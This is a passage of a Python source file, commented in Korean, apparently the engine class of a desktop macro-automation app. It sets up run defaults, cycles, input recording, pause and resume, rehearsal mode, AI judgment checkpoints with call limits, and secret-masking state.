    'find_click': '화면 인식 클릭', 'ui_element': '앱 요소 조작',
    'paste': '텍스트 붙여넣기', 'close_window': '창 닫기', 'capture_value': '변수에 값 저장', 'text_edit': '텍스트 가공',
    'browser': '웹페이지 조작', 'window_ctl': '창 크기·위치 조절', 'process_ctl': '프로그램 확인·종료',
    'screenshot': '화면 저장', 'notify': '알림 전송', 'file_op': '파일·폴더 작업', 'launch': '프로그램 실행',
    'run_command': '명령 실행', 'ai_task': 'AI에게 작업 요청',
}

# 🆕 실행 중 동작 - '모든 매크로 기본값'(학교 규칙)과 '이 매크로만'(반 규칙). 2026-12-17 사용자 결정.
# 매크로 파일에는 run_overrides(이 매크로만 다르게 한 칸)를 적고, 나머지 칸은 기본값을 따른다 - 기본값을
# 바꾸면 따르는 매크로가 모두 같이 바뀐다. 기본값은 앱 설정(macro_run_defaults)이고 서버가 set_run_defaults로 꽂는다.
# 아래 여섯 값을 따로 저장하는 것은 예전 RUNNIVE·글 형식·다른 도구가 읽을 수 있게 두는 것일 뿐, 판단은 run_overrides로 한다.
RUN_BEHAVIOR_FACTORY = {
    "skip_run_options_prompt": False, "hide_overlay": False, "use_antiban": True,
    "stop_on_user_input": False, "takeover_pause": False, "yield_to_others": False,
}
RUN_BEHAVIOR_KEYS = tuple(RUN_BEHAVIOR_FACTORY)
_RUN_DEFAULTS = dict(RUN_BEHAVIOR_FACTORY)


def set_run_defaults(values):
    """모든 매크로 기본값을 바꾼다(모르는 칸·참거짓이 아닌 값은 버리고 처음 값). 어느 엔진이 여는 파일이든 이 값을 따른다."""
    global _RUN_DEFAULTS
    merged = dict(RUN_BEHAVIOR_FACTORY)
    if isinstance(values, dict):
        merged.update({key: values[key] for key in RUN_BEHAVIOR_KEYS if isinstance(values.get(key), bool)})
    _RUN_DEFAULTS = merged
    return dict(merged)


def run_defaults():
    return dict(_RUN_DEFAULTS)


def run_overrides_from(data):
    """매크로 데이터에서 '이 매크로만' 칸. run_overrides가 없는 옛 파일은 기본값이 없던 때(처음 값)와 다른 칸만
    이 매크로만으로 본다 - 그때 기본값은 처음 값뿐이었으니, 같은 값은 '따름'으로 봐야 지금 동작도 안 바뀌고
    나중에 기본값을 바꿀 때 같이 따라온다."""
    if not isinstance(data, dict):
        return {}
    raw = data.get("run_overrides")
    if isinstance(raw, dict):
        return {key: raw[key] for key in RUN_BEHAVIOR_KEYS if isinstance(raw.get(key), bool)}
    overrides = {}
    for key in RUN_BEHAVIOR_KEYS:
        if data.get(key) is not None and bool(data[key]) != RUN_BEHAVIOR_FACTORY[key]:
            overrides[key] = bool(data[key])
    return overrides


class MacroEngine:
    def __init__(self, update_status_callback=None):
        self.is_running = False
        # 실행 번호 - 시작할 때마다 하나씩 는다(_this_run_check). is_running만 보면 정지 직후 다시
        # 시작했을 때 **앞 실행의 브라우저 기다림이 새 실행의 is_running=True를 보고 되살아난다.**
        self._run_generation = 0
        # 지금 돌고 있는 사이클이 몇 겹인가(_execute_cycle_logic). "이 사이클 중단"은 이 값이 0이면
        # 끊을 사이클이 없다 - 예전엔 그때 예외가 매크로 맨 바깥까지 올라가 **매크로 전체가 멈췄다.**
        self._active_cycle_depth = 0
        self.macro_thread = None
        self.update_status = update_status_callback
        # A run can finish on its own, through Stop, or through an exception. All three race with
        # the caller thread, so teardown and callbacks must be idempotent.
        self._run_finalize_lock = threading.Lock()
        # Serialize the complete check-and-start transition. API requests normally pass through
        # backend/server.py's lock, but hotkeys and integrations can call the engine directly.
        self._run_start_lock = threading.Lock()
        self._failsafe_lock = threading.Lock()      # 모서리 정지의 이유를 다 적기 전에 실행 기록을 닫지 않게(_corner_watch_loop)
        self._run_finalized = True
        self._normal_completion = False
        self.pending_stop_level = None
        # Recorded key-down/key-up events may span several replay steps. Keep track of keys owned
        # by the macro so an early stop or exception never leaves them logically held in Windows.
        self._held_input_lock = threading.Lock()
        self._held_keys = set()
        self._held_key_codes = {}       # 누른 키 이름 → 실제로 보낸 키(replay_key_code)
        # 지금 누르고 있는 마우스 버튼. 누른 동안은 백그라운드 트리거를 미룬다(그 클릭이 끌기가 된다).
        self._held_buttons = {}
        self._keys_before_replay = None        # 녹화를 재생하는 동안만: 그 전부터 눌려 있던 키들
        self._replay_ime_fixed = False         # 재생 중인 녹화가 첫 키에서 한/영을 맞췄는가
        self._trigger_deferred_at = None       # 조합 키 때문에 트리거를 미루기 시작한 때

        self.actions = {}
        self.action_order = []

        # cycles = [ { "name": "사이클 1", "actions": [ {"action_id": ..., "interval": ...}, ... ], "loop_mode": "once", ... } ]
        # NOTE: "actions" holds step-dicts (action_id + per-cycle overrides), matching the format
        # produced by /api/cycle/action/add and by load_from_file's migration. The legacy
        # "action_ids" (plain id list) format has been removed - see ROADMAP.md P0-1.
        self.cycles = [
            {
                "name": "사이클 1",
                "actions": [],
                "loop_mode": "once",
                "loop_count": 1,
                "loop_duration": 1.0,
                "loop_duration_unit": "초",
                "interval_type": "uniform",
                "intervals": [
                    {
                        "min": 1.0,
                        "max": 1.0,
                        "unit": "초",
                        "raw": "1.0"
                    }
                ],
                # 창 바인딩: enabled면 실행 시작마다 title_pattern(+process_name)으로 창을 찾아
                # 이 사이클의 상대 좌표 원점으로 삼는다. 없는 키는 어디서든 .get()으로 읽으므로
                # 이 기본값이 없는 옛 저장 파일도 그대로 동작한다 (= 기능 꺼짐).
                "window_binding": {
                    "enabled": False, "title_pattern": "", "process_name": "",
                    "align_enabled": False, "align_x": 0, "align_y": 0,
                    "align_width": 1280, "align_height": 720,
                },
            }
        ]
        self.conditions = []
        self.global_monitors = []
        # Runtime copies derived from global_sequence. These gain transient ids/cond_index aliases
        # and therefore must never replace the persisted list or alter the macro fingerprint.
        self._active_global_monitors = None
        self.triggered_condition = None
        # 📨 외부 프로그램이 보낸 신호 보관함. {신호이름: {status, message, at}}
        # 매크로를 시작할 때 비운다(clear_signals) - 어제 온 신호가 오늘 발동하면 안 된다.
        self._signal_inbox = {}
        # AI 판단 체크포인트. 프로그램 신호와 달리 질문/선택지/현재 변수를 판단 실행기에게
        # 명시적으로 내보내고, 같은 checkpoint_id의 답이 올 때까지 포그라운드 트리거가 멈춘다.
        # **판단 실행기마다 창구가 하나씩** 있다(judgment.EXECUTORS). 실행을 시작한 쪽이 아니라
        # 단계에 적힌 실행기 순서로 고른다 - 연결 안 된 실행기는 '없음'이지 다른 실행기로 바꾸지 않는다:
        #   connected_agent: 지금 Ornel에 연결된 AI(MCP). AI 실행은 그 실행 기록, 사람 실행은 서버가 붙이는
        #                    외부 판단 기록으로 내보낸다 - 어느 쪽이든 AI는 같은 도구로 답한다.
        #   human: 서버의 사람 판단 창구(앱 질문 창). 사람 실행·AI 실행 모두에 붙는다.
        self.agent_checkpoint_callback = None
        self.human_judgment_callback = None
        # AI 판단 기록(backend/judgment_history.py). 실제 실행에서 답이 정해질 때만 부른다 - 리허설 답은 가정이다.
        self.judgment_record_callback = None
        self.action_time_callback = None       # (액션, 걸린 초) - 화면의 '소요 시간'이 쓴다
        # 창 없이 터미널 AI에게 묻는 실행기들(claude_cli·codex_cli). {이름: 창구}. 서버가
        # backend/headless_judge.HeadlessJudge.attach로 채운다. 쓸 수 있는지는 cli_judgment_available(이름)로 본다
        # (설정에서 켰고 · 설치·로그인돼 있나). 비어 있으면(시험·CLI) 그 실행기는 '없음'이다.
        self.cli_judgment_callbacks = {}
        self.cli_judgment_available = None
        # 🤖 AI에게 일 시키기(ai_task) 창구 - (실행기, 폴더, 글, 고치기 허용, 제한 초) → headless_judge.TaskRun.
        # 같은 HeadlessJudge.attach가 채운다. 없으면 그 액션은 실패로 멈춘다.
        self.ai_task_runner = None
        # connected_agent 창구를 지금 쓸 수 있는가(서버가 채운다: 지금 Ornel에 연결된 AI가 있나).
        # 사람 실행·AI 실행이 **같은 함수**를 쓴다 - 실행을 누가 시작했는지는 보지 않는다.
        # 비어 있으면(시험·CLI) 창구가 붙어 있는 것만으로 쓸 수 있다고 본다.
        self.connected_agent_available = None
        self.metric_callback = None
        self._agent_decision_lock = threading.Lock()
        self._agent_decisions = {}
        self._active_agent_checkpoint = None
        self._agent_decision_event = threading.Event()
        # 실패하면 물어보기(on_error="ask")에서 '다시 시도'를 골랐는가 / 지금 몇 번째 다시 시도인가
        self._on_error_retry = False
        self._on_error_attempt = 0
        # AI가 이번 실행에서 길을 정했나(실패 처리를 고르거나 판단에 답했다) - 정했으면 {'what', 'by'}.
        # 그 뒤 되돌릴 수 없는 액션(보내기·삭제·결제) 앞에서 사람에게 묻는다(_guard_irreversible, 2026-12-12).
        self._ai_steered = None
        self._irreversible_ok_all = False   # 사람이 '이번 실행은 모두 진행'을 골랐다
        self.condition_thread = None
        # A per-run stop signal keeps a monitor from an old run from waking after a quick restart
        # and attaching itself to the new run's shared is_running=True state.
        self._condition_stop_event = threading.Event()
        self.current_cycle_idx = 0
        self.lock = threading.Lock()
        
        self.interval = 1.0
        self.use_antiban = True

        # Global repeat and sequence configurations
        self.global_cycle_order = "1"
        self.global_cycles = [] # Legacy list format (kept for old save-file compatibility)
        self.global_sequence = []  # [{"type":"cycle","cycle_index":...} | {"type":"trigger","condition_index":...,"is_background":bool,...}]
        self.global_loop_mode = "infinite"  # "infinite", "count", "duration"
        self.global_loop_count = 1
        self.global_loop_duration = 60.0  # seconds
        self.global_loop_duration_unit = "s"
        self._active_global_duration_seconds = None
        # global_start_time is a wall-clock timestamp consumed by overlay.js. Execution limits
        # use the separate monotonic value so changing the Windows clock cannot end or extend a run.
        self.global_start_time = 0
        self._global_start_mono = 0.0
        # 실행 중 플로팅 바(실행 상태 오버레이 창)를 아예 안 띄우는 옵션. 기본은 표시(False).
        self.hide_overlay = False
        # "매번 조금씩 다르게 움직이기". 켜져 있으면 모든 대기에 0~0.2초가 더 붙고 모든 클릭 좌표가
        # ±3px 흔들린다. 예전엔 하드코딩 True라 끌 방법이 아예 없었고, 그래서 "0.1초 대기"가
        # 실제로는 0.1~0.3초(최대 3배)로 도는데 사용자가 원인을 찾을 수단이 없었다.
        self.use_antiban = True

        # 화면 녹화 관련 상태. recording_paused는 훅을 풀지 않고 "기록만 잠깐 멈추는" 것이라
        # 녹화 중 창 전환·로그인·좌표 확인 같은 딴짓이 녹화본에 안 섞인다.
        # Mouse and keyboard callbacks run on separate hook threads. Stop must wait for a callback
        # that already entered, otherwise its final event can land after the preview copy was made.
        self._record_event_lock = threading.Lock()
        self._scene_capture = None
        self.recording_paused = False
        self.is_recording = False
        self.recorded_steps = []
        self.mouse_hook_handler = None
        self.keyboard_hook_handler = None
        self._record_hook_token = None
        self._record_hook_active_since = None
        self._record_wheel_remainder = 0
        self.recording_started_at = None   # Monotonic start of the current recording segment.
        self._recording_active_seconds = 0.0
        self._pending_record_steps = []   # stop_recording -> (미리보기) -> commit/discard 사이의 대기 버퍼
        self._pending_record_review = None
        self._pending_record_input_context = None
        self.record_countdown_sec = 3     # 녹화 시작 전 준비 시간(0이면 즉시 시작)

        # 녹화 옵션 (매크로 데이터가 아니라 앱 설정이라 저장 파일에는 넣지 않는다).
        # capture_key_up=False면 키를 눌렀다 뗀 것을 "탭" 한 스텝으로 합친다. 단, 누른 채로
        # 다른 동작을 한 경우(Shift+클릭 등)는 조합이 깨지므로 자동으로 down/up 원형을 유지한다
        # - _on_keyboard_recorded_event 참고.
        self.record_capture_key_up = False
        # 버튼을 누르지 않은 마우스 이동도 기록할지. hover로 메뉴가 펼쳐지는 UI 때문에 필요하지만
        # 켜면 이벤트 수가 크게 늘어나므로 기본은 꺼짐 + 아래 임계값으로 솎아낸다.
        self.record_capture_mouse_move = False
        self.record_move_min_interval = 0.05   # 초: 이 간격보다 촘촘한 이동은 버린다
        self.record_move_min_dist = 8          # px: 이만큼 움직이지 않으면 버린다
        self._pending_key_downs = {}           # key -> 누름과 자동 반복의 이벤트 인덱스
        self._record_blocked_keys = set()      # 일시정지 경계에 걸쳐 뗄 때까지 건너뛸 키
        self._record_key_names = {}            # 누르고 있는 글쇠 -> 누를 때의 키 이름
        self._record_late_key_ups = []        # 누르는 중인 클릭보다 먼저 뗀 Ctrl·Shift의 뗌(클릭이 끝나면 적는다)
        self._record_paused_at = None
        self._record_pauses = []               # (다시 시작한 시각, 멈춰 있던 초)
        self._record_skipped_buttons = False   # 녹화할 수 없는 마우스 옆 단추를 눌렀는가
        self._record_button_blocks = {}       # 누르고 있는 버튼 -> 일시정지 경계에 걸렸는지
        self._record_button_presses = {}      # 버튼마다 따로 누른 위치·시각·경로와 확인 그림을 기억한다.
        self._last_move_sample = None          # (시각, x, y)
        # 녹화 시작 시점의 바인딩된 창 클라이언트 원점 (left, top). None이면 절대 좌표로 저장.
        # 녹화는 훅으로 화면 절대 좌표를 받으므로, 끝낼 때 이 원점을 빼서 상대 좌표로 만든다.
        self._record_relative_origin = None

        self.variables = {}  # { "var_name": float_value }
        self.variable_initial = {}  # { "var_name": float_value } - set once when a name is first created, display-only (never read by execution logic)
        # 매크로 실행 입력 선언(4.0b, workflow_inputs). 매크로에 속하고 저장된다.
        self.inputs = []
        # 📍 PC마다 다른 값인 변수 이름(4차 점검 D6) - 꾸러미 새 판으로 바꿔도 이 PC의 초기값을 지킨다.
        self.per_pc_variables = []
        # 📰 이 매크로를 만든·마지막으로 저장한 앱 판(4차 점검 F2). 저장할 때 적는다 - 옛 파일엔 없다.
        self.created_with = ""
        self.saved_with = ""
        # 동작 규칙이 바뀐 것을 이 매크로에 이미 알렸나 - 서버가 (매크로, 규칙 id) → bool 함수를 채운다.
        self.behavior_notice_seen = None
        # 이번 실행에 받은 입력 값. **실행 내내 바뀌지 않고**, 실행이 끝나면 비운다.
        # 매크로 상태(variables 등)에는 절대 써 넣지 않는다 - 직접 실행은 편집기 엔진 그 자체가
        # 돌기 때문에, 써 넣으면 실행 뒤 💾 저장에 이번 값이 굳어 들어간다.
        self._run_inputs = {}
        # 비밀 입력 값은 따로 둔다. 실제 입력 동작에서만(allow_secrets) 펼치고 변수로는 못 옮긴다.
        self._run_secret_inputs = {}
        # 이번 실행에서 펼친 저장 비밀번호(${비밀:이름})의 값 - 메모리에만, 실행이 끝나면 비운다. 변수에 들어가려 하면
        # 가린다(_mask_known_secrets, 라운드 13): 명령 결과·웹에서 읽은 값에 되돌아온 비밀번호가 변수를 거쳐 💾 매크로
        # 파일·멈춘 자리·화면의 변수 칸에 그대로 남았다.
        self._resolved_secrets = set()

        self.condition_states = {}
        self._is_handling_trigger = False       # 백그라운드 감시가 넘긴 작업을 처리하는 중(_check_and_handle_trigger)
        self._time_sync_cache = {}              # 서버 시간 동기화 주소 -> 마지막으로 받은 시각 차이(_server_time_entry)
        self._time_sync_lock = threading.Lock()
        self._time_watch = {}                   # 시간 조건을 언제부터 지켜봤고 어느 회차를 썼는지(_time_watch_note) - 실행마다 비운다

        # 🖐 사람이 마우스를 잡으면 자동화가 물러난다(_user_took_over 참고).
        # **기본은 꺼둔다.** 켜져 있으면 마우스를 스칠 때마다 매크로가 멈추는데, 몇 시간짜리
        # 실행을 걸어두고 자리를 비운 사람에게는 그게 고장으로 보인다. 원하는 사람만 켠다.
        self.stop_on_user_input = False
        self.takeover_pause = False         # 🖐 잡으면 멈추는 대신 일시정지(4차 점검 B6) - 매크로 파일에 저장
        # 🕊 상시 감시: 이 매크로가 도는 중에 AI·중앙·명령줄·단축키 실행이 오면 잠시 일시정지해 비켜 주고, 끝나면 이어 간다(4차 점검 D1).
        self.yield_to_others = False
        self.user_takeover_threshold = 12   # px. 손떨림·터치패드 미세 이동은 무시한다.
        # ▶ 시작할 때 위 실행 설정(플로팅 바·조금씩 다르게·마우스 잡으면 멈추기)을 묻지 않는가.
        # 사용자가 시작 창에서 "다음부터는 이 설정을 따르고 묻지 않음"을 고르면 True가 되고,
        # 다른 실행 설정처럼 매크로 파일에 함께 저장된다. 사람이 거는 실행에서만 묻는다 -
        # AI·명령줄 실행은 이 값과 상관없이 저장된 설정대로 돈다.
        self.skip_run_options_prompt = False
        # 위 여섯 칸 중 '이 매크로만' 다르게 한 칸(나머지는 모든 매크로 기본값을 따른다). 처음엔 모두 따른다.
        self.run_overrides = {}
        self.follow_run_defaults()

        # 🪟 Ornel 창 안의 브라우저(backend/app_browser.AppBrowser). 서버가 시작할 때 꽂아 준다 -
        # 엔진은 그 브라우저를 만들거나 닫지 않는다(매크로가 끝나도 사용자가 보던 페이지는 남는다).
        self.app_browser = None
        # 리허설에서 앱 안 브라우저의 웹 단계를 어디까지 실제로 할지 - "read_only"(이동·읽기·확인·
        # 기다리기만) 또는 "all"(클릭·입력까지). ⚙️ 설정 → 실행에서 고른다.
        self.rehearsal_browser_mode = "read_only"
        # 관리형 Edge·디버깅 브라우저 방식의 웹 단계도 리허설에서는 Ornel 안 브라우저로 대신 해 볼지.
        # 서버가 앱 설정(기본 켜짐)으로 채운다.
        self.rehearsal_web_in_app = False
        # 이 리허설을 누가 시작했는가 - "human"(Ornel 화면의 🔍 리허설)일 때만 웹 단계가 사용자가 보는
        # Ornel 브라우저를 쓴다. 기본은 "agent"다: 서버의 시작 경로(/api/engine/start)가 앱 창에서 온
        # 요청을 확인했을 때만 "human"으로 바꾼다. AI 실행 엔진(agent_runtime)은 바꾸지 않으므로
        # AI 리허설은 브라우저 패널을 열거나 페이지를 움직이지 않는다(_rehearsal_web_plan).
        self.rehearsal_origin = "agent"
        # 🧮 AI 질문 상한(backend/ai_call_budget.py, 2026-11-24). 서버가 채운다: ai_call_limits() -> {"per_run", "per_day"},
        # ai_call_budget = 하루 몫(모든 실행이 함께). 비어 있어도 실행 한 번 몫(AI_CALLS_PER_RUN_DEFAULT)은 엔진이 지킨다 -
        # 상한을 잊고 연결하면 끝없이 묻는 엔진이 되는 기본값을 두지 않는다.
        self.ai_call_limits = None
        self.ai_call_budget = None
        self._ai_calls_this_run = 0
        self._ai_run_extra = 0

        # Dry-run (rehearsal) mode state - see _dry_run_simulate_action/_dry_run_check_trigger.
        self.dry_run = False
        self.dry_run_answer = None  # set by /api/engine/dry_run_answer while a question is pending
        self.dry_run_step_count = 0
        self.dry_run_event_callback = None  # wired to broadcast_dry_run_event in backend/server.py
        # Rehearsal follows variable branches for real, but those simulated values are not edits
        # to the saved macro. Keep their starting values and latest simulated writes separately so
        # persistence and final teardown can hide only rehearsal output while preserving a value
        # the user deliberately edits from the variable tab during the run.
        self._dry_run_variable_originals = None
        self._dry_run_variable_outputs = {}
        self._retain_dry_run_variable_outputs = False

        # Step mode (단계별 실행) state - see _await_step_gate/step_next. Deliberately separate
        # from dry_run: this steps a REAL run (actions actually fire), pausing before each step
        # until the user explicitly advances, whereas dry_run simulates actions and only ever
        # blocks to ask "assume this condition was detected?". The two are never on together.
        self.step_mode = False
        self.step_gate = threading.Event()
        self.step_highlight_callback = None  # wired to _show_step_highlight in backend/server.py
        self.step_hide_highlight_callback = None  # wired to _hide_step_highlight

        # 원격 알림 (Discord/Telegram) - 둘 다 backend/server.py의 startup_event에서 연결된다.
        # 엔진은 웹훅 URL이나 봇 토큰을 절대 속성으로 들고 있지 않는다: 보낼 땐 완성된 문구만
        # 콜백에 넘기고, 설정이 필요하면 콜백으로 그때그때 물어본다. 그래서 save_to_file이나
        # 스크립트 익스포트에 자격 증명이 새는 경로가 구조적으로 존재하지 않는다.
        self.notify_alert_callback = None   # _send_notify_alert(message)
        self.notify_config_callback = None  # _load_notify_config() -> dict
        # 💻 PC 화면 알림(🔔 알림 액션의 desktop). (제목, 문구) -> 띄웠으면 True. 앱이 없는 실행(시험·CLI)엔 없다.
        self.desktop_notify_callback = None

        # 변수 정체(stall) 감시 - _mark_variable_changed / _check_variable_stall.
        self._var_last_changed = {}         # 변수명 -> (마지막 값, time.monotonic())
        self._stall_alert_fired = None      # 마지막으로 알린 정체 (변수, 방향, 기준 시각) - 같은 정체는 한 번만 알린다
        self._var_last_moved = {}           # 변수명 -> {"up": 마지막으로 오른 시각, "down": 마지막으로 준 시각}
        self._var_start_values = {}         # 실행을 시작할 때의 값 - 첫 변화가 오른 것인지 준 것인지 가른다
        self._stall_last_check_mono = 0.0
        self._stall_watch_start_mono = 0.0

        # 창 바인딩 실행 문맥 - "지금 가장 안쪽에서 실행 중인 사이클"의 바인딩 상태.
        # _execute_cycle_logic 래퍼가 진입 시 설정하고 try/finally로 이전 값을 복원하므로
        # 중첩 실행(트리거가 다른 사이클을 실행하는 경우)에도 항상 현재 사이클 것만 보인다.
        # 사이클 밖(전역 시퀀스의 단독 액션 등)에서는 None = 상대 좌표 액션이 명확히 실패한다.
        self._current_bound_hwnd = None
        self._current_bound_window_rect = None  # (left, top, right, bottom) 클라이언트 영역, 화면 좌표
        # 🔐 이번 실행에서 마지막으로 클릭·키를 받은 창 (hwnd, 실행 파일 이름) - 비밀값 붙여넣기 직전에 맞대 본다.
        self._last_input_window = None

        # Floating execution-status window (replaces the old Tkinter ExecutionOverlay) - see
        # _report_execution_status. macro_core.py doesn't know HOW the overlay is shown (pywebview
        # window, or anything else) - that's owned by backend/execution_overlay_window.py and
        # wired up in backend/server.py, same indirection as the callbacks above.
        self.execution_status = {}
        self.execution_status_callback = None  # wired to broadcast_execution_status in backend/server.py
        self.overlay_show_callback = None  # wired to execution_overlay_window.show_overlay
        self.overlay_hide_callback = None  # wired to execution_overlay_window.hide_overlay

        # 마지막 실패 하나. 엔진은 실패할 때 이미 "어느 액션에서, 무엇을 하려다, 왜"를
        # 알고 있는데 그동안은 그걸 상태줄 문장 한 줄로만 흘려보냈다. 사용자는 로그를
        # 직접 읽어 내려가야 했고, 밤새 돌린 실행에서는 그 한 줄이 수백 줄 아래 묻혔다.
        # 여기 남겨두면 화면이 실패를 먼저 보여줄 수 있고, 창을 닫았다 열어도 남아 있다.
        self.last_failure = None
        self.failure_callback = None  # wired to broadcast_execution_failure in backend/server.py
        # 지금 실행 중인 스텝. 예외가 어디서 터졌는지 이름으로 말하려면 필요하다.
        self._current_step = None
        self._current_step_index = None
        self._current_step_raw_index = None
        # 직전 이미지 탐색의 진단 수치(요구 유사도 / 실제 최고 유사도). matchTemplate이
        # 이미 계산해둔 값이라 새로 만들어내는 정보가 아니다.
        self._last_find_diag = None
        # 탐색이 **실패했을 때만** 그때 쓴 화면과 찾던 대상을 잠깐 들고 있는다. 실패
        # 분석 패키지가 이걸 그대로 쓴다 - 실패한 뒤에 화면을 다시 찍으면 이미 다른
        # 화면이라 아무 소용이 없다. 성공한 스캔의 화면까지 들고 있으면 4K 다중 모니터
        # 에서 수십 MB를 계속 붙잡게 되므로 실패 시에만 남긴다.
        self._failure_screenshot = None
        self._failure_target_images = []
        # 이 실행이 무엇이고 누가 시켰는지. 화면과 실패 기록이 같은 값을 쓰게 한 곳에 둔다.
        self.macro_name = ""
        self.run_initiator = "사용자"
        self.run_id = None
        # `${비밀:이름}`을 실제 값으로 바꾸는 함수. backend/server.py가 채워준다.
        # 여기에 자격증명 저장소를 직접 들이지 않는 이유: macro_core는 파일도
        # 암호화도 모르는 채로 있어야 시험하기 쉽다.
        self.secret_resolver = None

        # 일시중지(Pause/Break 키 또는 UI). _pause_gate는 "실행해도 좋다"는 신호라 set이 정상,
        # clear가 멈춤이다(step_gate와 반대 방향이니 헷갈리지 말 것). 실행 루프들은
        # _wait_while_paused()에서 이 게이트가 다시 set될 때까지 블록된다.
        self.is_paused = False
        self._pause_gate = threading.Event()
        self._pause_gate.set()
        # 이번 실행에서 멈춰 있던 총 시간(초). "시간 지정" 반복/타임아웃이 멈춘 동안 흐르면
        # 재개하자마자 예산이 바닥나므로, 모든 경과시간 비교는 _now()를 쓴다.
        self._pause_total = 0.0
        self._pause_spans = []
        # 벽시계 값은 오버레이 표시용이고, 실제 경과시간 계산은 monotonic 값만 사용한다.
        self._paused_since = 0.0
        self._paused_since_mono = 0.0
        # 숨김 설정(hide_overlay) 때문에 안 떠 있던 플로팅 바를 일시중지가 강제로 띄웠는지.
        # 재개할 때 다시 숨겨서 사용자의 "숨기기" 설정을 존중하기 위한 기억이다.
        self._overlay_forced_by_pause = False

        # 중단 지점부터 재개 - 완전히 정지(F10/트리거의 "정지"/시간·횟수 제한 등)됐을 때
        # "어디서 멈췄는지"를 기억해뒀다가, 다음 시작 때 그 지점부터 이어갈 수 있게 한다.
        # 일시중지(Pause)와는 다른 기능이다: 일시중지는 스레드가 살아있는 채로 블록되는
        # 것이고, 이건 스레드가 완전히 끝난 뒤 새로 시작하면서도 이전 위치를 재현하는 것.
        # is_running이 True→False로 바뀔 때마다(어느 코드 경로에서든) 자동으로 갱신된다 -
        # 아래 is_running 프로퍼티의 setter 참고.
        self.last_stop_point = None  # {"sequence_item_index", "global_run_count", "variables", "timestamp", "label"} 또는 None
        self._current_seq_item_index = None   # _macro_loop가 지금 처리 중인 전역 시퀀스 항목의 인덱스
        self._current_state_is_temp = False   # 그 항목이 사이클 순서변경(ChangeOrder)의 임시 시퀀스에 속하는지
        self._resume_skip_index = None        # start_macro가 세팅, _macro_loop가 한 번 소비하고 비움
        self._resume_run_count = None
        self._resume_step_name = ""
        self._resume_step_more = {}           # {"pos": 실행 순서의 몇 번째, "runs": 그 액션을 이미 몇 번 했나}
        self._action_runs_done = 0
        self._trigger_item_acted = False      # 지금 전체 실행 항목(트리거)이 부른 사이클이 무언가를 했나
        self._resume_cycle_run = None         # (사이클 번호, 끝낸 바퀴 수)
        self._resume_item_runs = 0            # 이어 가는 항목을 몇 회 끝냈나(전체 실행 항목의 반복)
        # 지금 전체 실행 항목 안의 자리(_capture_stop_point가 읽는다). 트리거가 부른 사이클은 여기를 건드리지 않는다 -
        # 예전엔 _current_step*을 같이 써서, 트리거가 부른 사이클에서 멈추면 바깥 사이클의 엉뚱한 액션부터 이어 갔다.
        # _stop_frame은 고치지 않고 통째로 갈아 끼운다(정지는 다른 스레드에서 온다).
        self._stop_frame = None               # {"mode","row","total","step","step_name"}, 사이클 밖(항목 뒤 대기)이면 None
        self._stop_frame_ready = False        # 다음 _execute_cycle_logic이 그 항목의 사이클인가(한 번 쓰고 끈다)
        self._stop_item_runs = 0              # 지금 항목을 몇 회 끝냈나
        self._stop_point_lock = threading.RLock()

        # 특정 액션부터 시작 - "중단 지점 재개"와 같은 skip 매커니즘(_resume_skip_index)을
        # 전역 시퀀스 레벨에서 재사용하고, 그 사이클 안에서 몇 번째 액션부터인지는 여기 따로 저장.
        self._start_action_cycle_index = None  # 목표 사이클의 cycle_index (global_sequence 기준)
        self._start_action_a_idx = None        # 그 사이클의 current_actions[] 기준 인덱스 (raw 인덱스 아님)

        # Cache for _get_unique_action_name: set of every name currently in use, so a run of many
        # actions sharing one base_name (e.g. repeatedly capturing "좌클릭" without renaming) is
        # O(1) per collision check instead of re-scanning the whole action pool every time - see
        # that method's docstring. None means "not built yet / needs a full rebuild"; self-heals
        # whenever it's out of sync with len(self.actions) (covers every add/delete anywhere -
        # load_from_file, undo/redo, clear_all, split_record_action, etc.). The one external rename
        # path that changes a name WITHOUT changing the action count (backend/server.py's
        # /api/action/edit) explicitly calls invalidate_action_name_cache() to cover that gap.
        self._action_name_cache = None
        self._action_numbered_cache = None
        self._action_name_cache_size = -1
        self._action_name_counter_cursor = {}

        # 마지막으로 불러온 파일의 형식 버전. 새 매크로는 지금 형식으로 시작한다.
        self.loaded_schema_version = SCHEMA_VERSION

        # "저장 안 한 변경이 있는지"의 기준점. 갓 만든 빈 매크로는 저장할 게 없는 상태이므로
        # 여기서 확정해둔다 - 안 그러면 앱을 켜자마자 아무것도 안 했는데 종료 확인창이 뜬다.
        self._saved_fingerprint = None
        self.mark_saved()

    @property
    def is_running(self):
        return getattr(self, '_is_running_value', False)

    @is_running.setter
    def is_running(self, value):
        """일반 속성처럼 그냥 self.is_running = True/False로 쓰지만, True→False로 바뀌는
        순간(어느 코드 경로에서든 - F10, 트리거의 "정지", 시간·횟수 제한, 오류 등 20곳 가까이
        흩어져 있다) 자동으로 _capture_stop_point()를 호출해 "중단 지점부터 재개" 기능이
        쓸 위치 정보를 남긴다. 각 호출부를 일일이 찾아다니며 캡처 코드를 심을 필요가 없다."""
        was_running = getattr(self, '_is_running_value', False)
        self._is_running_value = value
        if was_running and not value:
            if getattr(self, "_normal_completion", False):
                self.last_stop_point = None
                if not getattr(self, "dry_run", False):
                    self._clear_resume_point()
            else:
                with self._stop_point_lock:      # 실행 스레드의 진행 기록과 같은 파일에 쓴다
                    self._capture_stop_point()

    @staticmethod
    def _reference_index(value, size):
        """Return a strict, in-range integer reference while accepting numeric strings."""
        try:
            index = int(value)
        except (TypeError, ValueError, OverflowError):
            return None
        if isinstance(value, bool):
            return None
        if isinstance(value, float) and value != index:
            return None
        return index if 0 <= index < size else None

    def _trigger_timeout_seconds(self, cfg, context, once_key):
        raw_value = cfg.get("timeout", 0.0)
        try:
            timeout = float(raw_value) * unit_to_seconds_multiplier(
                cfg.get("timeout_unit", "s"))
        except (TypeError, ValueError, OverflowError):
            timeout = math.nan
        if not math.isfinite(timeout) or timeout < 0:
            self._warn_step(
                context, ValueError(str(raw_value)), once_key=once_key)
            return None
        return timeout

    def _describe_sequence_item(self, item):
        """last_stop_point 표시용 - 전역 시퀀스 항목 하나(사이클 또는 트리거)를 사람이 읽을
        라벨로 바꾼다."""
        if not isinstance(item, dict):
            return "알 수 없는 실행 항목"
        if item.get("type") == "trigger":
            cond_idx = self._reference_index(
                item.get("condition_index", item.get("cond_index")),
                len(self.conditions))
            name = None
            if cond_idx is not None:
                name = self.conditions[cond_idx].get("name")
            return f"🎯 {name or '조건 대기'}"
        c_idx = self._reference_index(item.get("cycle_index", 0), len(self.cycles))
        if c_idx is not None:
            return self.cycles[c_idx].get("name", f"사이클 {c_idx+1}")
        return "알 수 없는 사이클"

    def _capture_stop_point(self, checkpoint=False):
